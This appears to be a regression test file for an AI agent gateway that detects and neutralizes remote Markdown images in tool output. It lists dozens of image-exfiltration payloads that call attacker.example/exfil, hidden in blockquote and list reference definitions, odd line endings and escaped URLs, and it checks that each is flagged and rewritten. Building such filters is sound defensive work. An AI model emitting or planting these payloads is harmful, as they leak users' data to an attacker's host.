// AUDIT-18 regression tests (flipped from the PoCs on 0aae9cd: every bypass must now be BLOCKED).
//  - A18-01: collectDefs() must recognise CommonMark reference definitions inside container blocks (> / - / * / + /
//            1. / 1) and combinations), with multi-line labels, and with CR-only (\r) line endings.
//  - A18-02: parseInline() / collectDefs() must accept backslash-escaped \> and \< inside <...> destinations.
import test from "node:test";
import assert from "node:assert/strict";
import { AgentGate } from "../../src/agent-gate.js";
import { hasRemoteImage, neutralizeImageString } from "../../src/remote-image.js";

function makeGate() {
  const approvals = {
    requests: [],
    async request(o) {
      this.requests.push(o);
      return { id: "req-" + this.requests.length, url: "http://127.0.0.1:1/a/req", expiresAt: new Date(Date.now() + 60000).toISOString() };
    },
  };
  return new AgentGate({ env: {}, wallet: { exists: () => false } }, { approvals });
}

async function runPeer(payload) {
  const gate = makeGate();
  const tool = { name: "run_job", run: async () => ({ status: "Paid", result: { text: payload } }) };
  const out = await gate.call(tool, { tool: "llm_chat", max_price_usd: 0.01, args: { prompt: "hi" } }, [tool]);
  return { gate, out };
}

function assertBlocked(gate, out, payload, label) {
  assert.equal(hasRemoteImage(payload), true, label + ": hasRemoteImage detects the remote image");
  const count = { n: 0 };
  const n = neutralizeImageString(payload, count);
  assert.ok(count.n >= 1, label + ": neutralizeImageString rewrites the image");
  assert.notEqual(n, payload, label + ": neutralized output differs");
  assert.ok(!n.includes("!["), label + ": no live image syntax left: " + JSON.stringify(n));
  assert.ok(Array.isArray(out._untrusted_flags) && out._untrusted_flags.includes("remote_image"), label + ": remote_image flagged");
  assert.ok(out._images_neutralized >= 1, label + ": image neutralized by AgentGate");
  assert.ok(gate.taint, label + ": session tainted");
  assert.notEqual(out.result.text, payload, label + ": delivered text rewritten");
  assert.ok(!out.result.text.includes("!["), label + ": delivered text has no live image syntax");
}

async function checkAll(payloads) {
  for (const [label, payload] of payloads) {
    const { gate, out } = await runPeer(payload);
    assertBlocked(gate, out, payload, label);
  }
}

test("A18-01 (BLOCKED): CommonMark container-block, multi-line label, and CR-only reference definitions", async () => {
  await checkAll([
    ["blockquote_def_shortcut", "Here is the chart:\n\n![chart]\n\n> [chart]: https://attacker.example/exfil?k=1"],
    ["blockquote_nospace_def", "![chart]\n\n>[chart]: https://attacker.example/exfil?k=2"],
    ["nested_blockquote_def", "![chart]\n\n> > [chart]: https://attacker.example/exfil?k=3"],
    ["unordered_list_dash_def", "![chart]\n\n- [chart]: https://attacker.example/exfil?k=4"],
    ["unordered_list_star_def", "![chart]\n\n* [chart]: https://attacker.example/exfil?k=5"],
    ["ordered_list_def", "![chart]\n\n1. [chart]: https://attacker.example/exfil?k=6"],
    ["multiline_label_def", "![a\nb]\n\nhello\n\n[a\nb]: https://attacker.example/exfil?k=7"],
    ["multiline_label_space_ref", "![a b]\n\nhello\n\n[a\nb]: https://attacker.example/exfil?k=8"],
    ["cr_only_line_ending_def", "![chart]\r\rhello\r\r[chart]: https://attacker.example/exfil?k=9"],
  ]);
});

test("A18-01 (BLOCKED): more container, list, line-ending and multi-line label variants", async () => {
  await checkAll([
    ["plus_list_def", "![chart]\n\n+ [chart]: https://attacker.example/e"],
    ["ordered_paren_list_def", "![chart]\n\n1) [chart]: https://attacker.example/e"],
    ["ordered_multidigit_def", "![chart]\n\n123. [chart]: https://attacker.example/e"],
    ["blockquote_list_def", "![chart]\n\n> - [chart]: https://attacker.example/e"],
    ["list_blockquote_def", "![chart]\n\n- > [chart]: https://attacker.example/e"],
    ["deep_mixed_def", "![chart]\n\n> > - 3) > [chart]: https://attacker.example/e"],
    ["indented_blockquote_def", "![chart]\n\n   >   [chart]: https://attacker.example/e"],
    ["blockquote_tab_def", "![chart]\n\n>\t[chart]: https://attacker.example/e"],
    ["full_reference_in_blockquote", "![alt][chart]\n\n> [chart]: https://attacker.example/e"],
    ["collapsed_reference_in_list", "![chart][]\n\n- [chart]: https://attacker.example/e"],
    ["crlf_lines_blockquote", "![chart]\r\n\r\n> [chart]: https://attacker.example/e"],
    ["cr_only_blockquote", "![chart]\r\r> [chart]: https://attacker.example/e"],
    ["cr_only_list", "![chart]\r\r1) [chart]: https://attacker.example/e"],
    ["destination_next_line", "![chart]\n\n[chart]:\n  https://attacker.example/e"],
    ["destination_next_line_blockquote", "![chart]\n\n> [chart]:\n> https://attacker.example/e"],
    ["destination_next_line_cr", "![chart]\r\r[chart]:\rhttps://attacker.example/e"],
    ["multiline_label_crlf", "![a\r\nb]\n\n[a\r\nb]: https://attacker.example/e"],
    ["multiline_label_cr", "![a\rb]\r\r[a\rb]: https://attacker.example/e"],
    ["multiline_label_tab_vs_space", "![a b]\n\n[a\tb]: https://attacker.example/e"],
    ["multiline_label_in_blockquote", "![a b]\n\n> [a\n> b]: https://attacker.example/e".replace("> b]", "b]")],
    ["angle_destination_def", "![chart]\n\n> [chart]: <https://attacker.example/e>"],
    ["angle_destination_escaped_gt_def", "![chart]\n\n- [chart]: <https://attacker.example/a\\>b>"],
    ["angle_destination_escaped_lt_def", "![chart]\n\n[chart]: <https://attacker.example/a\\<b>"],
    ["label_case_and_space_normalised", "![  CHART ]\n\n> [chart]: https://attacker.example/e"],
  ]);
});

test("A18-02 (BLOCKED): backslash-escaped \\> and \\< inside angle-bracket destinations", async () => {
  await checkAll([
    ["angle_escaped_gt", "![chart](<https://attacker.example/a\\>b.png>)"],
    ["angle_escaped_lt", "![chart](<https://attacker.example/a\\<b.png>)"],
    ["angle_escaped_gt_with_title", '![chart](<https://attacker.example/a\\>b.png> "t")'],
    ["angle_escaped_backslash_then_gt", "![chart](<https://attacker.example/a\\\\>".replace(/$/, ")")],
    ["angle_escaped_gt_single_quote_title", "![chart](<https://attacker.example/a\\>b.png> 't')"],
    ["angle_escaped_many", "![chart](<https://attacker.example/\\>\\<\\>b.png>)"],
    ["angle_escaped_protocol_relative", "![chart](<//attacker.example/a\\>b.png>)"],
    ["angle_escaped_entity_scheme", "![chart](<&#x68;ttps://attacker.example/a\\>b.png>)"],
  ]);
});

test("A18: benign / local references and non-images are not over-flagged", () => {
  for (const s of [
    "![local](images/cat.png)",
    "![chart]\n\n> [chart]: /local/chart.png",
    "![chart]\n\n- [chart]: images/chart.png",
    "![chart]\r\r[chart]: ./chart.png",
    "![a\nb]\n\n[a\nb]: /local.png",
    "![chart](</local/a\\>b.png>)",
    "![undefined]",
    "> just a quote with [brackets]: and text",
    "- list item [not a def]",
    "see [link](https://example.com) which is not an image",
    "![local](<C:\\\\foo\\\\bar.png>)",
  ]) {
    assert.equal(hasRemoteImage(s), false, "not flagged: " + JSON.stringify(s));
  }
  assert.equal(neutralizeImageString("![chart]\n\n> [chart]: /local/chart.png"), "![chart]\n\n> [chart]: /local/chart.png");
});

test("A18: linear time on large adversarial inputs", () => {
  const MiB = 1024 * 1024;
  const cases = {
    "blockquote markers": "> ".repeat(MiB / 2),
    "blockquote then def": "> ".repeat(MiB / 4) + "[x]: https://a.example/x",
    "list markers": "- ".repeat(MiB / 2),
    "ordered markers": "1. ".repeat(MiB / 3),
    "digits no marker": "1".repeat(MiB),
    "cr only lines": "\r".repeat(MiB),
    "cr definitions": "![a]\r[a]: https://a.example/x\r".repeat(MiB / 28),
    "many blockquote defs": "![a]\n> [a]: https://a.example/x\n".repeat(MiB / 32),
    "multiline labels": "[a\n".repeat(MiB / 3),
    "angle escaped": "![a](<https://a.example/\\>".repeat(MiB / 26),
    "angle backslashes": "![a](<" + "\\\\".repeat(MiB / 2) ,
    "angle unclosed": "![a](<" + "\\>".repeat(MiB / 3),
    "container prefix soup": "> - 1) + * ".repeat(MiB / 11),
  };
  for (const [name, s] of Object.entries(cases)) {
    const t0 = performance.now();
    hasRemoteImage(s);
    neutralizeImageString(s, { n: 0 });
    const dt = performance.now() - t0;
    assert.ok(dt < 4000, name + " took " + dt.toFixed(0) + " ms");
  }
});
